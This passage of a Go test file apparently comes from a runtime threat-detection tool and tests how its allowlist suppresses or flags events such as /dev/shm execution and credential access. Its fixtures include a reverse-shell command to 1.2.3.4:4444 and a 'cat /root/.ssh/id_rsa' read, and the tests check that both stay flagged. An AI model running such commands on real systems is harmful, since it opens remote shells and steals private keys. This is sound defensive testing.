	}
	if crypto.Severity != models.SeverityHigh {
		t.Errorf("severity = %q, want %q", crypto.Severity, models.SeverityHigh)
	}
	if crypto.RuleID != RuleCryptoMiner || crypto.RuleTitle != match.Title || crypto.MITRETechnique != match.MITRETechnique {
		t.Errorf("metadata not updated: %+v", crypto)
	}
	none := models.RuntimeEvent{
		Kind: models.RuntimeKindExec, Comm: "hstgr", Exe: "/dev/shm/hstgr.x/f",
		Args:     "/dev/shm/hstgr.x/f --status",
		Severity: models.SeverityCritical, RuleID: RuleMemfdExec, RuleTitle: "fileless", MITRETechnique: "T1620",
	}
	if match, ok := EvaluateEventWithAllowlist(&none, allowlist); ok {
		t.Fatalf("unexpected match after scoped suppression: %q", match.RuleID)
	}
	if none.RuleID != "" || none.RuleTitle != "" || none.MITRETechnique != "" || none.Severity != models.SeverityInfo {
		t.Errorf("suppressed event not cleared: %+v", none)
	}
}

func TestAllowlistRejectsNonSingleEventRuleScopes(t *testing.T) {
	for _, raw := range []string{
		"runtime-canary-access:/etc/vulnfrog/canary",
		"runtime-agentic-attack-chain:anything",
	} {
		if scope, matcher := parseAllowlistEntry(raw); scope != "" || matcher != "" {
			t.Errorf("parseAllowlistEntry(%q) = (%q, %q), want rejected", raw, scope, matcher)
		}
	}
}

func TestRuntimeAllowlistScopedPathGlobWithArgs(t *testing.T) {
	allowlist := []string{"runtime-memfd-exec:/dev/shm/hstgr.*/f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"}
	matching := models.RuntimeEvent{
		Kind: models.RuntimeKindExec,
		Comm: "f",
		Exe:  "/dev/shm/hstgr.ab12CD/f",
		Args: "f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20",
	}
	if match, ok := EvaluateEventWithAllowlist(&matching, allowlist); ok {
		t.Fatalf("matching glob event not suppressed: %s", match.RuleID)
	}
	if !MatchesAllowlistForRule(&matching, RuleMemfdExec, allowlist) {
		t.Error("matching glob event did not match its scoped rule")
	}
	rejected := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.ab12/evil", Args: "f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.ab12/sub/f", Args: "f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/other/f", Args: "f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.ab12CD/f", Args: "f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 21"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.ab12CD/f", Args: "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/evil", Args: "f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"},
		{Kind: models.RuntimeKindExec, Comm: "bash", Exe: "/usr/bin/bash", Args: "/dev/shm/hstgr.ab12CD/f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.ab12CD/f", Args: "/tmp/other/f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"},
	}
	for i, evt := range rejected {
		if MatchesAllowlistForRule(&evt, RuleMemfdExec, allowlist) {
			t.Errorf("rejected[%d] wrongly matched glob allowlist", i)
		}
		if match, ok := EvaluateEventWithAllowlist(&evt, allowlist); !ok || match.Severity != models.SeverityCritical {
			t.Errorf("rejected[%d] not detected as critical: %q ok=%v", i, match.RuleID, ok)
		}
	}
}

func TestRuntimeAllowlistScopedPathGlobWithoutArgs(t *testing.T) {
	allowlist := []string{"runtime-memfd-exec:/dev/shm/hstgr.*/f"}
	allowed := models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/f"}
	if match, ok := EvaluateEventWithAllowlist(&allowed, allowlist); ok {
		t.Fatalf("allowed glob event not suppressed: %s", match.RuleID)
	}
	rejected := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "evil", Exe: "/dev/shm/evil"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/sub/f"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/evil", Args: "/dev/shm/hstgr.XyZ9/f"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/f", Args: "f --top 15" + truncatedCmdlineMarker},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/f", Args: "f --top\x00 15"},
	}
	for i, evt := range rejected {
		if MatchesAllowlistForRule(&evt, RuleMemfdExec, allowlist) {
			t.Errorf("rejected[%d] wrongly matched glob allowlist", i)
		}
		if match, ok := EvaluateEventWithAllowlist(&evt, allowlist); !ok || match.RuleID != RuleMemfdExec || match.Severity != models.SeverityCritical {
			t.Errorf("rejected[%d] not detected as critical memfd exec: %q ok=%v", i, match.RuleID, ok)
		}
	}
	defaultShm := models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "evil", Exe: "/dev/shm/evil"}
	if match, ok := EvaluateEventWithAllowlist(&defaultShm, nil); !ok || match.RuleID != RuleMemfdExec || match.Severity != models.SeverityCritical {
		t.Fatalf("default /dev/shm exec with empty allowlist not flagged: %q ok=%v", match.RuleID, ok)
	}
}

func TestValidateRuntimeAllowlist(t *testing.T) {
	valid := []string{
		"/dev/shm/hstgr.",
		"custom-monitor",
		"198.51.100.5",
		"[2001:db8::1]:443",
		"runtime-suspicious-outbound:[2001:db8::1]:443",
		"runtime-memfd-exec:/dev/shm/hstgr.*/f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20",
		"runtime-memfd-exec:/dev/shm/hstgr.*/f",
		"/dev/shm/hstgr.*/f",
		"/opt/app/worker-*/bin/run",
		" /dev/shm/hstgr. ",
		"",
	}
	got, err := ValidateRuntimeAllowlist(valid)
	if err != nil {
		t.Fatalf("ValidateRuntimeAllowlist(valid) error: %v", err)
	}
	want := []string{
		"/dev/shm/hstgr.",
		"custom-monitor",
		"198.51.100.5",
		"[2001:db8::1]:443",
		"runtime-suspicious-outbound:[2001:db8::1]:443",
		"runtime-memfd-exec:/dev/shm/hstgr.*/f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20",
		"runtime-memfd-exec:/dev/shm/hstgr.*/f",
		"/dev/shm/hstgr.*/f",
		"/opt/app/worker-*/bin/run",
	}
	if len(got) != len(want) {
		t.Fatalf("ValidateRuntimeAllowlist = %#v, want %#v", got, want)
	}
	for i := range want {
		if got[i] != want[i] {
			t.Errorf("ValidateRuntimeAllowlist[%d] = %q, want %q", i, got[i], want[i])
		}
	}
	invalid := []string{
		"*",
		"runtime-memfd-exec:*",
		"/*",
		"/dev/shm/*",
		"runtime-memfd-exec:/dev/shm/*",
		"/dev/shm/*/f",
		"/tmp/*",
		"/dev/shm/**/f",
		"sh*",
		"/dev/shm/hstgr.[",
		"/dev/shm/hstgr.*/../f",
		"runtime-memfd-exec:/dev/shm/../*",
		"/a*/b",
		"/dev/shm/hstgr.*/f\x00",
		"/dev/shm/hstgr.*/bin-*/f",
		"/opt/a*/b*/run",
		"/dev/shm/hstgr.[a/b]/f",
	}
	for _, entry := range invalid {
		if _, err := ValidateRuntimeAllowlist([]string{entry}); err == nil {
			t.Errorf("ValidateRuntimeAllowlist(%q) succeeded, want error", entry)
		}
	}
	if err := ValidateRuntimeAllowlistEntry("/dev/shm/hstgr.[a/b]/f"); err == nil {
		t.Error("ValidateRuntimeAllowlistEntry accepted slash inside character class")
	}
	if _, err := ValidateRuntimeAllowlist([]string{"/opt/app/worker-*/bin/run"}); err != nil {
		t.Errorf("valid worker glob rejected: %v", err)
	}
	if key := AllowlistDedupKey("runtime-memfd-exec:/dev/shm/hstgr.*/f --Top 15"); key != "runtime-memfd-exec:/dev/shm/hstgr.*/f --Top 15" {
		t.Errorf("glob dedup key = %q", key)
	}
	if key := AllowlistDedupKey("/dev/shm/hstgr.*/f"); key != "/dev/shm/hstgr.*/f" {
		t.Errorf("unscoped glob dedup key = %q", key)
	}
}

func TestAllowlistPathGlobCharClassSegmentBoundary(t *testing.T) {
	allowlist := []string{"/dev/shm/hstgr.[^z]/f"}
	evt := models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.a/b/f"}
	if MatchesAllowlistForRule(&evt, RuleMemfdExec, allowlist) {
		t.Fatal("character class matched across slash boundary")
	}
	if _, ok := EvaluateEventWithAllowlist(&evt, allowlist); !ok {
		t.Fatal("slash-crossing candidate was suppressed")
	}
	valid := models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.a/f"}
	if !MatchesAllowlistForRule(&valid, RuleMemfdExec, allowlist) {
		t.Fatal("single-segment glob candidate did not match")
	}
}

func TestAllowlistPathGlobRejectsMalformedArgsForNonExecEvents(t *testing.T) {
	allowlist := []string{"/dev/shm/hstgr.*/f"}
	valid := []models.RuntimeEvent{
		{Kind: models.RuntimeKindFileOpen, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/f", FilePath: "/dev/shm/hstgr.XyZ9/f", Args: "f"},
		{Kind: models.RuntimeKindNetConnect, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/f", DestIP: "198.51.100.5", DestPort: 443, Args: "f"},
	}
	for i, evt := range valid {
		if !MatchesAllowlist(&evt, allowlist) {
			t.Errorf("valid[%d] did not match allowlist glob", i)
		}
	}
	malformed := []models.RuntimeEvent{
		{Kind: models.RuntimeKindFileOpen, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/f", FilePath: "/dev/shm/hstgr.XyZ9/f", Args: "f --top 15" + truncatedCmdlineMarker},
		{Kind: models.RuntimeKindFileOpen, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/f", FilePath: "/dev/shm/hstgr.XyZ9/f", Args: "f --top\x00 15"},
		{Kind: models.RuntimeKindNetConnect, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/f", DestIP: "198.51.100.5", DestPort: 443, Args: "f --top 15" + truncatedCmdlineMarker},
		{Kind: models.RuntimeKindNetConnect, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/f", DestIP: "198.51.100.5", DestPort: 443, Args: "f --top\x00 15"},
	}
	for i, evt := range malformed {
		if MatchesAllowlist(&evt, allowlist) {
			t.Errorf("malformed[%d] matched allowlist glob despite malformed args", i)
		}
	}
}

func TestAllowlistFilePathGlobMatchesWithKnownExecutable(t *testing.T) {
	evt := models.RuntimeEvent{
		Kind:     models.RuntimeKindFileOpen,
		Comm:     "cat",
		Exe:      "/usr/bin/cat",
		FilePath: "/root/.ssh/id_rsa",
		Args:     "cat /root/.ssh/id_rsa",
		UID:      1000,
	}
	allowlist := []string{RuleCredentialAccess + ":/root/.ssh/id_*"}
	if !MatchesAllowlistForRule(&evt, RuleCredentialAccess, allowlist) {
		t.Fatal("file-path glob failed to match FilePath when Exe was populated")
	}
	if _, ok := EvaluateEventWithAllowlist(&evt, allowlist); ok {
		t.Fatal("credential access event matching scoped file-path glob was not suppressed")
	}
}
